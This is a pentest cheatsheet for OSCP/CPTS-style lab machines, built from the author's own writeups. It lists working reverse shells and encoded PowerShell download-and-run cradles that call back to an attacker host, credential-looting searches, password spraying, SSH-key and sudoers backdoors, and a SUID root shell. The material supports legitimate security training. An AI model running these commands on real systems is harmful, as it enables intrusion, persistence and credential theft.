---
title: "Cheatsheets"
description: "My pentest flow from recon to root, plus Active Directory, built from my own writeups. For OSCP / CPTS-style exams."
order: 2
tree: true
---

> **How to use this.** Work top to bottom, the way you'd work a box. Each step starts with the questions to ask yourself; the commands answer them. *Seen in* links go to the writeup where I actually used it. Set the variables once (below) and every command copies and runs as-is.

## Set up

```bash
export IP=10.129.x.x        # target
export LHOST=10.10.x.x      # your VPN IP: ip a show tun0
export DOMAIN=box.htb       # from nmap / the redirect
echo "$IP $DOMAIN" | sudo tee -a /etc/hosts
```

- `tee -a` appends to the file; `sudo` because `/etc/hosts` belongs to root.
- Add every new vhost you find to the same line: `echo "$IP staging.$DOMAIN" | sudo tee -a /etc/hosts`.

## Recon

**Ask:** Is the host up? Which TCP ports are open, and what versions? Did I scan *all* 65535 ports? Anything on UDP?

```bash
nmap -sC -sV -oA initial $IP
nmap -p- --min-rate 1000 -oA allports $IP
nmap -sC -sV -p 22,80,8080 -oA targeted $IP
sudo nmap -sU --top-ports 50 $IP
```

- `-sC` default scripts (titles, banners, certs) · `-sV` version detection · `-oA <name>` save normal/grep/XML output.
- `-p-` all 65535 ports · `--min-rate 1000` send at least 1000 packets/s so it finishes.
- `-p 22,80,8080` re-run scripts only on the ports the full scan found.
- `-sU` UDP (needs root, slow) · `--top-ports 50` only the most common.
- `-Pn` skip the ping check when nmap says *"Host seems down"*.

*Seen in:* [Layover](/writeups/machines/layover/) (needed `-Pn` and `-p-`), [Stream](/writeups/machines/stream/) (the service I needed only showed up on a full re-scan).

## Enumeration

### Web

**Ask:** Does it redirect to a hostname (add it to hosts)? What is the stack and **exact version** (footer, About page, headers, `/api/version`)? Hidden directories? Other vhosts? What do the JS files reveal? Is my input reflected (SSTI), fetched (SSRF), parsed as XML (XXE), or sent to a shell?

```bash
whatweb http://$DOMAIN
curl -sI http://$DOMAIN
```

- `whatweb` fingerprints frameworks and versions · `curl -s` silent, `-I` headers only (look at `Server`, `X-Powered-By`).

**Directories**

```bash
ffuf -u http://$DOMAIN/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-words.txt -fs 1234
gobuster dir -u http://$DOMAIN -w /usr/share/wordlists/dirb/common.txt -x php,txt
```

- `FUZZ` marks where each word goes · `-w` wordlist.
- `-fs 1234` hide responses of that size (the "not found" page that still returns 200) · `-fc 302` hide a status code · `-mc all` show every code.
- `-k` ignore a self-signed TLS certificate · gobuster `-x php,txt` also try those extensions.
- Run once without filters, note the size of the junk response, then filter it.

*Seen in:* [Cohort](/writeups/machines/cohort/) (`-k -fs 908`), [Touch](/writeups/machines/touch/) (`-fc 302`), [Stream](/writeups/machines/stream/) (found `/actuator`), [Orion](/writeups/machines/orion/), [Connected](/writeups/machines/connected/).

**Virtual hosts**

```bash
ffuf -u http://$DOMAIN -H "Host: FUZZ.$DOMAIN" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fs 178
```

- `-H "Host: FUZZ.$DOMAIN"` keeps the IP and swaps the Host header, so the server picks a different site.
- `-fs` = size of the default page (learn it from the first run).

*Seen in:* [Silentium](/writeups/machines/silentium/) (`staging`), [Helix](/writeups/machines/helix/) (`flow`), [Nexus](/writeups/machines/nexus/) (`git`, `billing`).

**Quick wins to check**

- **Exposed `.git`** → read the history for secrets that were "removed". [Nexus](/writeups/machines/nexus/)
- **Spring Boot `/actuator`** → `/actuator/heapdump`, then `strings -n 6 heapdump | grep -i pass`. [Stream](/writeups/machines/stream/)
- **Version endpoints** like `/api/version`. [Cohort](/writeups/machines/cohort/)
- **JS bundles** leak API routes and how auth is checked. [TwoMillion](/writeups/machines/twomillion/), [Principal](/writeups/machines/principal/)
- **JWT cookies** → decode at jwt.io; check the claims and the algorithm. [DutyBound](/writeups/machines/dutybound/), [Principal](/writeups/machines/principal/)

**Input probes**

| Behaviour | First probe | Seen in |
| --- | --- | --- |
| Input rendered back | polyglot `${{<%[%'"}}%\.`, then `{{7*7}}` / `${7*7}` to identify the template engine | [TakeOff](/writeups/machines/takeoff/), [JinjaCare](/writeups/challenges/web/jinjacare/), [Spookifier](/writeups/challenges/web/spookifier/) |
| Database errors | a single `'`; then `sqlmap -r req.txt --batch` | [Connected](/writeups/machines/connected/) |
| XML accepted | a `<!DOCTYPE>` with an external entity pointing at `file:///etc/passwd` | [Stream](/writeups/machines/stream/) |
| Server fetches a URL you give | `http://127.0.0.1:<port>/`; if blocked try `127.1` or `0x7f000001` | [Cohort](/writeups/machines/cohort/) |
| Field ends up in a shell command | `;id`, `$(id)`, `` `id` `` | [TwoMillion](/writeups/machines/twomillion/), [Enigma](/writeups/machines/enigma/) |

- `sqlmap -r req.txt` replays a request saved from Burp (right-click → Copy to file) · `--batch` accepts default answers.

### SMB

**Ask:** Null or guest session? Which shares can I read? Any files with credentials (scripts, configs, binaries)? Can I list users?

```bash
nxc smb $IP -u '' -p '' --shares
nxc smb $IP -u 'guest' -p '' --shares
smbclient -N -L //$IP
smbclient -N //$IP/share
```

- `nxc` = NetExec · `-u '' -p ''` null session · `--shares` lists shares *with your access level*.
- `smbclient -N` no password · `-L` list shares · inside a share: `recurse ON`, `prompt OFF`, `mget *` downloads everything.
- A share that isn't a Windows default (`ADMIN$`, `C$`, `IPC$`, `NETLOGON`, `SYSVOL`) is the first thing to read.

*Seen in:* [Support](/writeups/machines/support/) (the `support-tools` share held `UserInfo.exe` with an LDAP password inside).

### NFS

```bash
showmount -e $IP
sudo mkdir -p /mnt/nfs && sudo mount -t nfs $IP:/srv/share /mnt/nfs -o vers=3,nolock
```

- `showmount -e` lists exports and who may mount them (`*` = anyone).
- `vers=3,nolock` avoids the most common mount errors.
- Look for documents with credentials; `no_root_squash` in the export can also mean root on the box.

*Seen in:* [Enigma](/writeups/machines/enigma/) (an onboarding PDF with webmail creds).

### LDAP

```bash
ldapsearch -x -H ldap://$IP -s base namingcontexts
ldapsearch -x -H ldap://$IP -D "user@$DOMAIN" -w 'PASS' -b "DC=box,DC=htb" "(objectClass=user)" sAMAccountName description info
```

- `-x` simple auth · `-H` server · `-s base namingcontexts` asks for the domain's base DN without logging in.
- `-D` who to bind as · `-w` password · `-b` where to search · the filter and attribute names come last.
- Read `description` and `info`: admins leave passwords there.

*Seen in:* [Support](/writeups/machines/support/) (password in the `info` attribute).

### Databases

```bash
mysql -h 127.0.0.1 -u root -p'PASS' dbname -e 'show tables;'
sqlite3 app.db .dump
impacket-mssqlclient "$DOMAIN/user:PASS@$IP" -windows-auth
```

- `mysql -p'PASS'` no space after `-p` · `-e` run one query and exit.
- `sqlite3 file .dump` prints the whole database as SQL.
- `mssqlclient -windows-auth` uses a domain/Windows account; inside it: `enum_impersonate`, `exec_as_login <user>`, `enable_xp_cmdshell`, `xp_cmdshell whoami`.

*Seen in:* [Orion](/writeups/machines/orion/), [Enigma](/writeups/machines/enigma/) (MySQL user table), [Reactor](/writeups/machines/reactor/) (SQLite), [Unclaimed](/writeups/machines/unclaimed/) (MSSQL impersonation → `xp_cmdshell`), [Touch](/writeups/machines/touch/) (MySQL root running as SYSTEM).

### Other ports

| Port | Service | First move |
| --- | --- | --- |
| 21 | FTP | `ftp $IP` as `anonymous` with an empty password |
| 22 | SSH | usually needs creds; check the version for auth bypasses ([DoubleTake](/writeups/machines/doubletake/)) |
| 23 | Telnet | check the version ([Orion](/writeups/machines/orion/), local-only there) |
| 161/udp | SNMP | `snmpwalk -v2c -c public $IP` (`-c` community string) |
| 3389 | RDP | `xfreerdp /v:$IP /u:user /p:'PASS' /cert:ignore /dynamic-resolution` ([Layover](/writeups/machines/layover/), [Touch](/writeups/machines/touch/)) |
| 5985 | WinRM | `evil-winrm -i $IP -u user -p 'PASS'` once you have creds |
| 9100 | Printer (PJL) | filesystem commands can read and write files ([Paperwork](/writeups/machines/paperwork/)) |

## Vulns and CVEs

**Ask:** What is the exact product and version? Is there a public exploit? Does it need authentication? Have I *read* the PoC before running it?

```bash
searchsploit freepbx
searchsploit -x php/webapps/52031.php
searchsploit -m php/webapps/52031.php
```

- `-x` read an exploit in the terminal · `-m` copy it into the current folder.
- Also search the web for `<product> <version> CVE` and check GitHub Security Advisories.
- If a PoC needs auth you don't have, look for a different bug or a way to get an account (password reset, registration).

**Where the version came from in my writeups**

| Source | Seen in |
| --- | --- |
| Page footer | [Layover](/writeups/machines/layover/) (Craft CMS 5.9.8) |
| About / Help dialog | [Enigma](/writeups/machines/enigma/), [Helix](/writeups/machines/helix/) (NiFi 1.21.0) |
| `/api/version` | [Cohort](/writeups/machines/cohort/) (marimo 0.20.4) |
| Account / profile menu | [Spindle](/writeups/machines/spindle/) (Langflow 1.10.0 → CVE-2026-9198) |
| `/openapi.json` (`info.version`) of an internal API | [Spindle](/writeups/machines/spindle/) (LiteLLM 1.83.3 → CVE-2026-42271) |
| Response headers / page source | [Reactor](/writeups/machines/reactor/) (Next.js 15.0.3) |
| `searchsploit` | [Connected](/writeups/machines/connected/) (FreePBX) |
| `dpkg -l` on the box | [Cohort](/writeups/machines/cohort/) (a held-back PackageKit) |
| `--version` of an odd SUID binary | [Spindle](/writeups/machines/spindle/) (old `ntfs-3g` with a GitHub advisory; a dead end there) |
| No version at all: the box's IIS logo + "what IIS bug just came out?" | [DarkTrust](/writeups/machines/darktrust/) (site timed out; NemesIIS → CVE-2026-142748) |
| A PoC index searched for recent Windows local privesc bugs | [DarkTrust](/writeups/machines/darktrust/) (Servicing Stack, "Trustfall" → CVE-2026-88235) |

## Foothold

**Listener**

```bash
rlwrap nc -lvnp 4444
```

- `-l` listen · `-v` verbose · `-n` no DNS lookups · `-p` port · `rlwrap` gives you arrow keys and history.
- For the reverse-shell one-liner itself, use a generator such as revshells.com and pick the language the target has.
- Catching Meterpreter or a staged payload? `nc` can't; use Metasploit's [`multi/handler`](#mf-listener-as-a-job). To build a payload file (`.exe`, `.elf`, `.dll`, web shell), see [msfvenom](#mf-payload-files-with-msfvenom).

**Make the shell usable**

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# press Ctrl+Z
stty raw -echo; fg
export TERM=xterm
```

- `pty.spawn` gives a real terminal · `stty raw -echo` passes keys like Ctrl+C and Tab to the remote shell · `fg` brings it back.

*Seen in:* [Silentium](/writeups/machines/silentium/), and my FireFlow notes (not published yet).

**Windows reverse shell (PowerShell)**

```bash
cp /usr/share/nishang/Shells/Invoke-PowerShellTcp.ps1 rev.ps1
echo "Invoke-PowerShellTcp -Reverse -IPAddress $LHOST -Port 443" >> rev.ps1
python3 -m http.server 80
rlwrap nc -lvnp 443
CMD="IEX(New-Object Net.WebClient).DownloadString('http://$LHOST/rev.ps1')"
B64=$(echo -n "$CMD" | iconv -t UTF-16LE | base64 -w0)
# then have the target run:  powershell -nop -w hidden -enc $B64
```

- A `bash -i >& /dev/tcp/…` one-liner does nothing on Windows: there is no bash. Use nishang's `Invoke-PowerShellTcp` (`sudo apt install nishang`).
- `echo … >> rev.ps1` adds the call at the bottom, so the script connects back as soon as it's loaded.
- `iconv -t UTF-16LE | base64 -w0`: `-enc` wants base64 of *UTF-16LE* text, one line. Encoding it means no quotes break when the command goes through an exploit's `--cmd`.
- `-nop` no profile · `-w hidden` no window.

*Seen in:* [DarkTrust](/writeups/machines/darktrust/) (sent through the NemesIIS PoC).

**A more stable way in: plant an SSH key**

```bash
ssh-keygen -t ed25519 -f ./key -N ''
# on the target, as the user you want:
mkdir -p ~/.ssh && echo '<contents of key.pub>' >> ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys
ssh -i ./key user@$IP
```

- `-t ed25519` key type · `-f` file name · `-N ''` no passphrase.

*Seen in:* [TakeOff](/writeups/machines/takeoff/), [Paperwork](/writeups/machines/paperwork/), [DevHub](/writeups/machines/devhub/).

**Moving files**

```bash
python3 -m http.server 8000                                 # on Kali, in the folder with the file
wget http://$LHOST:8000/linpeas.sh -O /tmp/linpeas.sh        # Linux target
curl http://$LHOST:8000/linpeas.sh -o /tmp/linpeas.sh        # Linux target, no wget
iwr http://$LHOST:8000/winPEASx64.exe -OutFile C:\Windows\Temp\wp.exe   # Windows PowerShell
curl.exe -o C:\Users\Public\tool.exe http://$LHOST:8000/tool.exe       # Windows, any shell
impacket-smbserver share . -smb2support                      # on Kali, then on Windows: copy \\LHOST\share\file .
scp ./file user@$IP:/tmp/                                    # when you have SSH
```

- `-O` / `-o` output file · `iwr` = `Invoke-WebRequest` · `-smb2support` makes the share work with modern Windows.
- Type `curl.exe`, not `curl`: in Windows PowerShell `curl` is an alias for `iwr` and takes different flags. `C:\Users\Public` is writable by everyone.

*Seen in:* [Connected](/writeups/machines/connected/) (linpeas over HTTP), [TwoMillion](/writeups/machines/twomillion/) (`scp` of a PoC), [Unclaimed](/writeups/machines/unclaimed/) (`iwr`), [DarkTrust](/writeups/machines/darktrust/) (`iwr` for the PoC and DLL, `curl.exe` for GodPotato).

## Lateral movement

**Ask:** What credentials live on this box? Who are the real users? Does any password I've found work somewhere else (another user, SSH, the database, the web app)? What is listening only on localhost?

### LM: Linux

**Loot credentials**

```bash
find / \( -name ".env" -o -name "*.conf" -o -name "config*.php" -o -name "*.kdbx" \) 2>/dev/null | grep -v '^/proc'
grep -rniE "pass(word)?|secret|token" /var/www /opt /etc 2>/dev/null | head -50
env
cat ~/.bash_history
grep -E 'sh$' /etc/passwd
```

- `\( … -o … \)` match any of the names · `2>/dev/null` hide permission errors.
- `grep -rniE` recursive, show line numbers, case-insensitive, extended regex.
- `env` shows environment variables (apps love putting passwords there).
- Users with a real shell (`sh$`) are the accounts worth targeting.

*Seen in:* [Orion](/writeups/machines/orion/), [Nexus](/writeups/machines/nexus/), [TwoMillion](/writeups/machines/twomillion/) (`.env`), [Silentium](/writeups/machines/silentium/) (`env`), [Spindle](/writeups/machines/spindle/) (`env` held an API key and the internal LiteLLM URL), [DoubleTake](/writeups/machines/doubletake/) (Firefox `logins.json`).

**Reach internal services (port forwarding)**

```bash
ss -tulnp
ssh -L 8080:127.0.0.1:8080 user@$IP
ssh -L 8081:127.0.0.1:8081 -L 4840:127.0.0.1:4840 user@$IP
```

- `ss -tulnp` TCP + UDP, listening, numeric, with the owning process. Anything on `127.0.0.1` is a lead.
- `-L <local port>:<host as seen from the target>:<port>` then browse `http://127.0.0.1:8080` on Kali. Repeat `-L` for more ports.
- No SSH? `chisel`: on Kali `chisel server -p 9001 --reverse`, on the target `chisel client $LHOST:9001 R:8080:127.0.0.1:8080`. For whole subnets (CPTS pivoting), look at ligolo-ng.

*Seen in:* [Silentium](/writeups/machines/silentium/) (Gogs on 3001), [DevHub](/writeups/machines/devhub/) (Jupyter, internal API), [Helix](/writeups/machines/helix/) (OPC UA).

### LM: Windows

Same questions, different syntax:

| On Linux | On Windows |
| --- | --- |
| `id` | `whoami /all` |
| `cat /etc/passwd` | `net user` |
| `ls /home` | `dir C:\Users` |
| `~/.bash_history` | `(Get-PSReadLineOption).HistorySavePath` |
| `grep -ri pass` | `Select-String -Pattern pass` |
| `2>/dev/null` | `-ErrorAction SilentlyContinue` |
| `ss -tulnp` | `netstat -ano` |
| `ps aux` | `tasklist` / `Get-Process` |
| `su user` | `runas` / `RunasCs` |
| SSH | WinRM (`evil-winrm`) or RDP (`xfreerdp`) |

**Who to move to**

```powershell
whoami /all
net user
net localgroup administrators
net localgroup "Remote Management Users"
net localgroup "Remote Desktop Users"
dir C:\Users
```

- `whoami /all` your user, groups and privileges in one go.
- The groups tell you which door a user can walk through: **Remote Management Users** → WinRM, **Remote Desktop Users** → RDP, **Administrators** → `psexec` / `wmiexec`.
- `dir C:\Users` everyone who has ever logged in here has a profile folder.

- First check you aren't *already* the user who owns the interesting stuff (`whoami`, then list your own profile): on DarkTrust the web shell was already `svc_web`.

*Seen in:* [Unclaimed](/writeups/machines/unclaimed/) (`net user` + `net localgroup administrators` pointed at `svc_wtbackup` as the next account), [DarkTrust](/writeups/machines/darktrust/) (`net user sarah` showed **Remote Desktop Users**, and 3389 was open).

**Find saved credentials**

```powershell
cmdkey /list
type (Get-PSReadLineOption).HistorySavePath
Get-ChildItem C:\inetpub, C:\Users, C:\ProgramData -Recurse -Include *.config,*.ini,*.xml,*.txt,*.kdbx -ErrorAction SilentlyContinue | Select-String -Pattern "pass" -List
Get-ChildItem C:\ -Recurse -Include *.txt,*.ps1,*.bat,*.xml,*.config,*.ini,*.rdp,*.kdbx -ErrorAction SilentlyContinue | Select-String -Pattern "sarah" -List | Select Path
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
```

- `cmdkey /list` credentials Windows saved for other hosts or users.
- `(Get-PSReadLineOption).HistorySavePath` the PowerShell history file, Windows' `.bash_history`. **(standard)**
- `Select-String -List` first hit per file (Windows `grep -l`) · `-Include` which extensions to read · `web.config` under `C:\inetpub` often holds a database connection string.
- Search for the *next user's name*, not only "pass": a file that mentions them is often their saved login. `| Select Path` prints just the file names.
- `Winlogon` may hold an auto-logon `DefaultUserName` / `DefaultPassword`. **(standard)**
- A database on the box can store credentials for *other* accounts: on Unclaimed, MSSQL's credential store held `svc_wtbackup`'s password, read with PowerUpSQL's `Get-MSSQLCredentialPasswords` (watch for `len()` truncating it; `datalength()` is right).
- Client apps save sessions too. `C:\Program Files\WinSCP\WinSCP.ini` (or `HKCU\Software\Martin Prikryl\WinSCP 2\Sessions`) has `HostName`, `UserName` and a hex `Password`. That password is only obfuscated: decode it offline with the host and user, as in [DarkTrust](/writeups/machines/darktrust/) (decode script in the writeup).

*Seen in:* [Unclaimed](/writeups/machines/unclaimed/) (MSSQL stored credential), [DarkTrust](/writeups/machines/darktrust/) (`cmdkey` and `web.config` empty, the username search found `WinSCP.ini`).

**MSSQL: move between logins**

```sql
SELECT DISTINCT b.name FROM sys.server_permissions a JOIN sys.server_principals b ON a.grantor_principal_id = b.principal_id WHERE a.permission_name = 'IMPERSONATE';
EXECUTE AS LOGIN = 'svc_reports';
SELECT SYSTEM_USER;
EXEC xp_cmdshell 'whoami /priv';
```

- The first query lists the logins you are allowed to impersonate.
- `EXECUTE AS LOGIN` switches to that login for the rest of the session · `SELECT SYSTEM_USER` confirms who you are now.
- `xp_cmdshell` runs a Windows command as the SQL Server service account, if that login may use it.

*Seen in:* [Unclaimed](/writeups/machines/unclaimed/) (impersonating `svc_reports`).

**Log in as the next user**

```bash
evil-winrm -i $IP -u $USER -p "$PASS"
evil-winrm -i $IP -u $USER -H <NT hash>
xfreerdp /v:$IP /u:$USER /p:"$PASS" /cert:ignore /dynamic-resolution
impacket-wmiexec "$DOMAIN/$USER:$PASS@$IP"
impacket-psexec "$DOMAIN/$USER:$PASS@$IP"
```

- `evil-winrm` WinRM on 5985 · `-H` pass the hash instead of a password.
- `xfreerdp` RDP on 3389 · `/cert:ignore` skip the certificate prompt · `/dynamic-resolution` the desktop follows the window size. Sometimes only one of WinRM / RDP lets a user in, so try both.
- `wmiexec` / `psexec` need local admin: `wmiexec` runs as that user, `psexec` installs a service and gives SYSTEM (louder).

*Seen in:* [Support](/writeups/machines/support/) (`evil-winrm`, later `wmiexec` with a Kerberos ticket), [Unclaimed](/writeups/machines/unclaimed/) (`evil-winrm`), [Touch](/writeups/machines/touch/) (`evil-winrm` refused, `xfreerdp` worked), [Layover](/writeups/machines/layover/) (`xfreerdp`), [DarkTrust](/writeups/machines/darktrust/) (`xfreerdp` as sarah; Server Core opens SConfig, option 15 gives PowerShell).

**Run a command as another user (standard)**

```powershell
runas /user:BOX\otheruser cmd.exe
.\RunasCs.exe otheruser 'Passw0rd!' "cmd /c whoami"
```

- `runas` asks for the password interactively, so it only works in RDP. In a reverse shell or WinRM, `RunasCs` takes the password as an argument.

**Load tools and reach internal services**

```powershell
IEX (New-Object Net.WebClient).DownloadString('http://<LHOST>:8000/script.ps1')
Set-ExecutionPolicy Bypass -Scope Process -Force
netstat -ano | findstr LISTENING
tasklist /fi "PID eq 1234"
.\chisel.exe client <LHOST>:9001 R:8080:127.0.0.1:8080
```

- `<LHOST>` is your Kali IP: the Kali shell variables don't exist on the target.
- `IEX (…DownloadString)` loads a script straight into memory, nothing written to disk · `Set-ExecutionPolicy Bypass -Scope Process` lets a downloaded `.ps1` / `.psm1` run in this window only. To copy files, see [Moving files](#n-moving-files) or `evil-winrm`'s `upload`.
- `netstat -ano` = `ss -tulnp` (`-o` shows the owning PID) · `tasklist /fi "PID eq …"` names the process.
- `chisel.exe` works the same as on Linux, with the server on Kali.

*Seen in:* [Unclaimed](/writeups/machines/unclaimed/) (`IEX` to load the fixed PowerUpSQL script), [DarkTrust](/writeups/machines/darktrust/) (`IEX` for the reverse shell and PrivescCheck).

### LM: Crack and reuse

Works the same whatever the target runs: everything here happens on Kali.

**Crack hashes**

```bash
hashcat -m 3200 hash.txt /usr/share/wordlists/rockyou.txt
hashcat -m 13400 --username kdbx.hash /usr/share/wordlists/rockyou.txt
```

- `-m` hash type, then the hash file and the wordlist. `hashcat --identify hash.txt` suggests the mode.
- `*2john` output starts with `filename:` · hashcat chokes on that prefix, so add `--username` (or cut it off).

| hashcat `-m` | john `--format` | Hash | Seen in |
| --- | --- | --- | --- |
| 0 | `Raw-MD5` | MD5 | [Reactor](/writeups/machines/reactor/) (CrackStation was enough) |
| 1000 | `NT` | NTLM | — |
| 3200 | `bcrypt` | bcrypt `$2*$` | [Enigma](/writeups/machines/enigma/) |
| 5600 | `netntlmv2` | NetNTLMv2 (Responder) | [Noxious](/writeups/sherlocks/noxious/) |
| 13100 | `krb5tgs` | Kerberoast TGS | [Campfire-1](/writeups/sherlocks/campfire-1/) (defender side) |
| 18200 | `krb5asrep` | AS-REP roast | [Campfire-2](/writeups/sherlocks/campfire-2/) (defender side) |
| 13400 | `KeePass` | KeePass | [Obscure](/writeups/challenges/forensics/obscure/) |
| 10700 | `PDF` | PDF | [Helix](/writeups/machines/helix/) (guessing beat cracking) |

**When the wordlist fails: rules and masks**

```bash
hashcat -m 0 hash.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule
hashcat -m 0 hash.txt -a 3 '?u?l?l?l?l?l?d?d'
hashcat -m 0 hash.txt -a 3 '?d?d?d?d?d?d'
hashcat -m 0 hash.txt -a 6 /usr/share/wordlists/rockyou.txt '?d?d?d?d'
```

- Rules (`-r`): when the password is probably based on a real word. This is the usual choice after a plain wordlist fails. `best64.rule` is the quick one; the other rule files are in `/usr/share/hashcat/rules/`.
- Masks (`-a 3`): when you know the format, such as a password policy, a PIN or a partial password. `?l` lowercase · `?u` uppercase · `?d` digit · `?s` symbol · `?a` any of them. Fixed characters go in as-is (`'Summer?d?d?d?d'`).
- Both ideas together: `-a 6` adds a mask to the end of each word, such as `rockyou.txt '?d?d?d?d'` for words followed by a year. `-a 7` puts the mask in front instead.

**Crack with John the Ripper**

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
john --format=bcrypt --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt --rules hash.txt
john --show hash.txt
john --list=formats | grep -i md5
```

- No `--format`: john guesses from the hash, and warns when several formats fit (raw MD5 vs NTLM look the same). Set `--format` from the table above when it does.
- `--rules` mangles each wordlist entry (capitals, digits on the end, leetspeak) · slower, but catches `Password1`-style passwords rockyou misses.
- Already cracked = john prints nothing the second time. It's saved in `~/.john/john.pot`; read it with `--show`.

**Files to hashes (`*2john`)**

```bash
zip2john backup.zip > zip.hash
rar2john archive.rar > rar.hash
pdf2john secret.pdf > pdf.hash
office2john report.docx > office.hash
keepass2john vault.kdbx > kdbx.hash
ssh2john id_rsa > ssh.hash
john --wordlist=/usr/share/wordlists/rockyou.txt zip.hash
```

- Each tool turns a locked file into a hash line john (or hashcat with `--username`) can crack · then crack it like any other hash.
- `ssh2john` is for a passphrase-protected private key (`ENCRYPTED` in its header).
- `command not found`? The script is in `/usr/share/john/` (e.g. `python3 /usr/share/john/ssh2john.py id_rsa`, `perl /usr/share/john/pdf2john.pl secret.pdf`).

*Seen in:* [Obscure](/writeups/challenges/forensics/obscure/) (`keepass2john` on the recovered vault).

**John's single mode (try this first)**

```bash
unshadow passwd shadow > unshadowed.txt
john --single unshadowed.txt
john --single --format=Raw-MD5 users.hash
```

- Single mode builds its guesses from what's *in the hash file*: the username, the full name (GECOS field) and the home directory, then runs them through its mangling rules. No wordlist, and it finishes in seconds.
- That's why it's strong: people build passwords from their own name, and rockyou has never heard of your target's name.
- Example (made up): `/etc/passwd` has `rgonzalez:x:1001:1001:Rosa Gonzalez:/home/rgonzalez:/bin/bash`, and the password is `Gonzalez1`. rockyou won't have it; `--single` tries `Gonzalez` with a digit on the end and gets it right away.
- `unshadow` glues `passwd` and `shadow` back together so the GECOS field is there · without it single mode only has the username.
- Hashes from a web-app database? Write them as `username:hash`, one per line, so single mode has a name to work with.

**Try every password everywhere**

```bash
nxc ssh $IP -u users.txt -p passwords.txt --continue-on-success
nxc smb $IP -u users.txt -p passwords.txt --continue-on-success
```

- `-u` / `-p` take a single value *or* a file · `--continue-on-success` keeps going after the first hit.

*Seen in:* [Enigma](/writeups/machines/enigma/), [TwoMillion](/writeups/machines/twomillion/), [Silentium](/writeups/machines/silentium/), [DoubleTake](/writeups/machines/doubletake/) (all password reuse).

## Privesc: Linux

**Ask, in this order:** Can I `sudo` anything? What groups am I in, and what do they own? SUID binaries or capabilities? What runs as root (processes, timers, cron) and can I influence it? What listens only on localhost? Are the kernel and packages old? Am I in a container or the `docker` group?

```bash
sudo -l
id
find / -group "$(id -gn)" -not -path '/proc/*' 2>/dev/null
find / -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
ps -ef --forest | less -S
systemctl list-timers --all
cat /etc/crontab; ls -la /etc/cron.*
ss -tulnp
uname -a; cat /etc/os-release
dpkg -l | grep '^hi'
```

- `sudo -l` what you may run as root → look it up on GTFOBins.
- `find -group "$(id -gn)"` files your group owns (swap in any group from `id`).
- `-perm -4000` SUID files · `getcap -r /` binaries with capabilities.
- `ps -ef --forest` every process as a tree; `less -S` stops long lines wrapping. Look for root processes and odd flags.
- `list-timers --all` scheduled systemd jobs; a custom timer is a strong lead.
- `dpkg -l | grep '^hi'` packages pinned so they never update.
- Automate it too: `linpeas.sh` (everything) and `pspy64` (watch processes start, catches cron jobs).

| You found | Then | Seen in |
| --- | --- | --- |
| A `sudo` entry | GTFOBins for that binary | — |
| Your group owns a file a root service reads | edit that file | [DutyBound](/writeups/machines/dutybound/), [Principal](/writeups/machines/principal/) |
| A root timer or service running a script | change what it runs or reads | [Nexus](/writeups/machines/nexus/), [Stream](/writeups/machines/stream/), [Connected](/writeups/machines/connected/) |
| A root service on localhost | forward it and attack it | [Reactor](/writeups/machines/reactor/), [Orion](/writeups/machines/orion/), [Silentium](/writeups/machines/silentium/), [DevHub](/writeups/machines/devhub/) |
| An old kernel or held package | look up its CVE | [TwoMillion](/writeups/machines/twomillion/), [Cohort](/writeups/machines/cohort/) |
| `docker` group or a container with host mounts | write into the host through the mount | [TakeOff](/writeups/machines/takeoff/), [DoubleTake](/writeups/machines/doubletake/) |
| A container whose `env` points at an API on the Docker gateway (`172.17.0.1`) | `curl` it from inside, get its version; a bug in that service runs on the host | [Spindle](/writeups/machines/spindle/) (LiteLLM, CVE-2026-42271) |
| A root job that loads plugins / models from a directory you can write | drop a shared library it will `dlopen()` (here ONNX Runtime custom ops listed in `manifest.json`) | [Spindle](/writeups/machines/spindle/) |

**Once something runs your command as root**

```bash
cp /bin/bash /tmp/rootbash; chmod u+s /tmp/rootbash
/tmp/rootbash -p
```

- `chmod u+s` sets SUID so the copy runs as its owner (root) · `-p` tells bash to keep those privileges.

```bash
echo 'youruser ALL=(ALL) NOPASSWD: ALL' > /etc/sudoers.d/pwn && chmod 440 /etc/sudoers.d/pwn
sudo -i
```

- The sudoers route, for when a SUID copy misbehaves: a drop-in rule letting `youruser` run anything as anyone with no password · `chmod 440` because sudo ignores drop-ins with loose permissions · `sudo -i` opens a root login shell.

*Seen in:* [DutyBound](/writeups/machines/dutybound/), [Reactor](/writeups/machines/reactor/), [TakeOff](/writeups/machines/takeoff/), [Spindle](/writeups/machines/spindle/) (sudoers route).

## Privesc: Windows

**Ask:** What privileges and groups do I have? Are credentials stored anywhere? Can I modify a service or scheduled task? What does winPEAS flag?

```powershell
whoami /priv
whoami /groups
net user
net localgroup administrators
cmdkey /list
.\winPEASx64.exe
IEX (New-Object Net.WebClient).DownloadString('http://<LHOST>/PrivescCheck.ps1'); Invoke-PrivescCheck
```

- `whoami /priv` the single most useful command here (see the table) · `cmdkey /list` saved credentials.
- `PrivescCheck` (itm4n) is a PowerShell-only winPEAS, loaded in memory with `IEX`. It didn't run on DarkTrust, so keep winPEAS and manual checks as a fallback.

| Privilege | What it gives you | Seen in |
| --- | --- | --- |
| `SeImpersonatePrivilege` | SYSTEM with a "potato" tool (GodPotato, PrintSpoofer) | [DarkTrust](/writeups/machines/darktrust/) |
| `SeBackupPrivilege` | read any file: `robocopy /b <dir> C:\Windows\Temp <file>`, or `reg save hklm\sam` + `reg save hklm\system` | [Unclaimed](/writeups/machines/unclaimed/) |
| `SeRestorePrivilege` | write any file | [Unclaimed](/writeups/machines/unclaimed/) |
| `SeDebugPrivilege` | dump LSASS for credentials | — |

```bash
impacket-secretsdump -sam sam -system system LOCAL
```

- Offline: reads hashes out of the saved SAM and SYSTEM hives (`LOCAL` = from files, not over the network).

**SeImpersonate → SYSTEM (GodPotato)**

```powershell
cd C:\Users\Public
curl.exe -o gp.exe http://<LHOST>/GodPotato-NET4.exe
.\gp.exe -cmd "cmd /c whoami"
```

